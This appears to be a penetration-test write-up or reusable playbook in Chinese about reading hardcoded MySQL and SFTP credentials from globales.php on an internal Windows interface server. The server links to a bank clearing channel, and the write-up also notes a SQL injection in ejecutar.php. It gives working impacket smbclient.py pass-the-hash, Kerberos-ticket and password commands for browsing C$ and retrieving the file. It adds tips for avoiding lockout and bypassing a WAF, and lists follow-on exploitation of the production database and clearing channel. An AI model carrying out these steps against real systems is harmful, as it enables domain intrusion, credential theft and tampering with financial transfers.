# 接口调度站 globales.php 明文硬编码 MySQL 与 SFTP 凭据

## 影响面
站点 Web 根目录（`C:\Apache24-interfaces\htdocs`）下的 `globales.php` 用 `mysqli_connect` 明文写着 MySQL 生产库账号口令，
并明文写着两组 `sftp://` 传输账号（内部文件服务器 + 清算/Interbanking 通道）。
该库即接口作业的定义源（`transferencias` / `pasos` / `acciones`），据此可读写接口定义、替换投放目标、接入清算通道。

同站 `ejecutar.php` 以 Web 进程的 Windows NTLM 身份（`DOM\srvinter`）取当前用户后**直接字符串拼接**查询该库：

```
where u.nombre='${user}'
and   t.idTransferencia=${param}
```

`${param}` 直接来自请求参数（本例 `?tran=88`），未过滤 → 同时是未授权 SQL 注入面。

## 前置条件
1. 能到达目标主机 `445/tcp`（经 SOCKS5 / 端口转发 / 内网跳板）。
2. 对该 Windows 应用主机具备读权限之一：
   - 域管账号 NT 哈希（impacket `smbclient.py -hashes` PtH）
   - 有效域票据（`-k -no-pass`）
   - webshell / 任意文件读（如 SQL Server `OPENROWSET(BULK)`）
3. Web 根目录通常位于系统盘：`C:\Apache24-interfaces\htdocs`。

## 步骤 1：SMB 只读读取（PtH 示例）
```bash
smbclient.py -hashes ':<NT_HASH>' -no-pass -target-ip <APP_HOST> '<DOMAIN>/<admin_user>@<APP_HOST>'
```
命令集内：
```
use C$
cd Apache24-interfaces\htdocs
ls
get globales.php
```
也可在交互命令列表里直接 `cat globales.php` 看原文，不落盘。

其他凭证形态等价：
```bash
# 票据
KRB5CCNAME=./admin.ccache python3 smbclient.py -k -no-pass <DOMAIN>/<user>@<APP_HOST>
# 明文口令
python3 smbclient.py '<DOMAIN>/<user>:<PASS>'@<APP_HOST>
```

## 步骤 2：判据（三处同时出现即成立）
1. `mysqli_connect('localhost', '<DB_USER>', '<DB_PASS>', '<DB_NAME>')`
   —— 口令是可直接登录的明文，不是占位符，也不是从外部未落盘配置 include 进来的。
2. `sftp://<user>:<pass>@<file_server>:<port>`
   —— 至少一组；本例两组（内部文件服务器 :56320、清算通道 :8822）。
3. 同目录/同站存在调用方（`ejecutar.php`、作业调度脚本），用该配置建立 `mysqli` 连接并拼接 SQL。

## 步骤 3：确认该库就是作业定义源（只读即可）
`ejecutar.php` 关键逻辑：
- 从 `$_SERVER['AUTH_USER']`（或等价变量）取 Windows 身份 `DOM\srvinter`；
- 以拼接字符串查询：

```sql
select ... from transferencias t
join usuarios u on ...
where u.nombre='<当前Windows用户>'
  and t.idTransferencia=<请求传入的 tran>
```
- 关联读取 `pasos` / `acciones` 得到该接口作业的每一步动作。

## 失败时的常见原因
- **445 不通**：先验隧道（对目标 445 做 CONNECT / `nc -zv`），别把本地代理监听端口当目标。
- **共享被拒**：PtH 必须用 NT 哈希（不是 LM 哈希）；RID500 的哈希通常可直接用；票据需 `klist` 可见且未过期；注意别触发账号锁定。
- **路径不对**：目录名可能是 `Apache24` / `Apache24-interfaces` / `xampp`；先 `dir C$` 列根目录，再逐层进 `htdocs`。
- **配置不在 globales.php**：跟着 `index.php` 及各作业入口的 `require` / `include` 找实际加载的文件；有的部署会把连接串再拆到 `config\` 子目录。
- **文件是 PHP 源码但被公网 WAF 挡**：改走 SMB / 主机侧读文件，不要从公网绕。

## 后续利用面（需另行授权后再做）
- 直连 MySQL 生产库：读/改接口定义、作业参数、投放目标与清算账户。
- 用两组 SFTP 账号横向：内部文件服务器可写投放文件；清算通道账号直接对接银行/Interbanking 通道。
- 经 `ejecutar.php` 的 `${user}` / `${param}` 拼接做 SQL 注入，扩到任意查询。

## 证伪条件
若 `globales.php` 中上述字符串为占位符，或 `getConexion` 实际从外部未落盘配置加载，或账号已被禁用，则本结论不成立。
本次只做文件原文读取，**未做任何数据库或 SFTP 登录验证**（受"仅只读 SMB"护栏限制）；复用时应先做一次低影响登录判权。

## 证据要点（脱敏）
- 目标：`<APP_HOST>`（SRVAPLIC03），站点 `http://interfaces.<DOMAIN>:8090/`
- 文件：`C:\Apache24-interfaces\htdocs\globales.php`
- 读取方式：域管 PtH → `C$` → 只读 `cat`
- 原文关键行（口令已脱敏）：
```
mysqli_connect('localhost', '<DB_USER>', '<REDACTED>', '<DB_NAME>')
sftp://<sftp_user>:<REDACTED>@<file_server>.<DOMAIN>:56320
sftp://<sftp_user2>:<REDACTED>@<clearing_host>:8822
```